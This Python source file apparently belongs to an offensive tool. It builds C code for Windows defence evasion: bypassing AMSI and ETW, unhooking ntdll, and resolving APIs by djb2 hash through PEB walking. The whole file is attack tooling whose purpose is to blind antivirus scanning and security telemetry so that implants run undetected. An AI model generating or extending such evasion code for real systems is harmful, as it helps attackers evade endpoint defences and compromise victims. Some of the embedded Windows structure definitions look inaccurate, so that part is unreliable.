from evasions import EVASIONS, EvasonHelpers


class EvasionBuilder:
    def __init__(self, prefix="GC", hash_algo="djb2"):
        self.prefix = prefix
        self.hash_algo = hash_algo
        self.techniques = {}
        self.helpers = EvasonHelpers(prefix, hash_algo)

    def add_technique(self, name):
        if name not in EVASIONS:
            raise ValueError(f"Unknown evasion technique {name}")

        cls = EVASIONS[name]
        self.techniques[name] = cls(self.prefix)

    def add_techniques(self, names):
        for name in names:
            self.add_technique(name)

    def generate_headers(self):
        decls = []
        for name, tech in self.techniques.items():
            decls.append(tech.generate_header_declaration())
        return "\n".join(decls)

    def generate_helpers_c(self):
        code = []
        code.append(self.helpers.generate_hash_function())
        code.append(self.helpers.generate_get_proc_by_hash())
        code.append(self.helpers.generate_peb_read_x64())
        code.append(self.helpers.generate_peb_read_x86())

        for name, tech in self.techniques.items():
            if hasattr(tech, 'generate_helpers'):
                code.append(tech.generate_helpers())

        return "\n".join(code)

    def generate_implementation_c(self):
        code = []
        hash_funcs = {
            "AmsiScanBuffer": 0x0,
            "EtwEventWrite": 0x0,
            "NtFlushInstructionCache": 0x0,
            "NtOpenSection": 0x0,
            "NtMapViewOfSection": 0x0,
            "NtUnmapViewOfSection": 0x0,
            "NtClose": 0x0,
        }

        for name in hash_funcs:
            hash_funcs[name] = self._djb2_hash(name)

        for tech_name, tech in self.techniques.items():
            if tech_name == "amsi-bypass":
                code.append(tech.generate_implementation(hash_funcs["AmsiScanBuffer"]))
            elif tech_name == "etw-bypass":
                code.append(tech.generate_implementation(hash_funcs["EtwEventWrite"]))
            elif tech_name == "unhook-ntdll":
                code.append(tech.generate_implementation(
                    hash_funcs["NtOpenSection"],
                    hash_funcs["NtMapViewOfSection"],
                    hash_funcs["NtUnmapViewOfSection"],
                    hash_funcs["NtClose"]
                ))

        return "\n".join(code)

    def _djb2_hash(self, name):
        h = 5381
        for c in name:
            h = ((h << 5) + h) + ord(c)
        return h & 0xFFFFFFFF

    def generate_full_c_source(self):
        return f"""
#include <windows.h>
#include <intrin.h>

#ifndef CONTAINING_RECORD
#define CONTAINING_RECORD(address, type, field) \\
    ((type *)((char *)(address) - (char *)(&((type *)0)->field)))
#endif

typedef struct _PEB_LDR_DATA {{
    ULONG Length;
    BOOLEAN Initialized;
    HANDLE SsHandle;
    LIST_ENTRY InMemoryOrderModuleList;
}} PEB_LDR_DATA, *PPEB_LDR_DATA;

typedef struct _PEB {{
    BOOLEAN InheritedAddressSpace;
    BOOLEAN ReadImageFileExecOptions;
    BOOLEAN BeingDebugged;
    BOOLEAN SpareBool;
    PVOID Mutant;
    PVOID ImageBaseAddress;
    PPEB_LDR_DATA Ldr;
}} PEB, *PPEB;

typedef struct _LDR_DATA_TABLE_ENTRY {{
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InMemoryOrderModuleList;
    PVOID BaseAddress;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
    PVOID DllBase;
}} LDR_DATA_TABLE_ENTRY, *PLDR_DATA_TABLE_ENTRY;

{self.generate_helpers_c()}

{self.generate_implementation_c()}
"""

    def generate_full_header(self):
        return f"""
#pragma once

#include <windows.h>

{self.generate_headers()}
"""
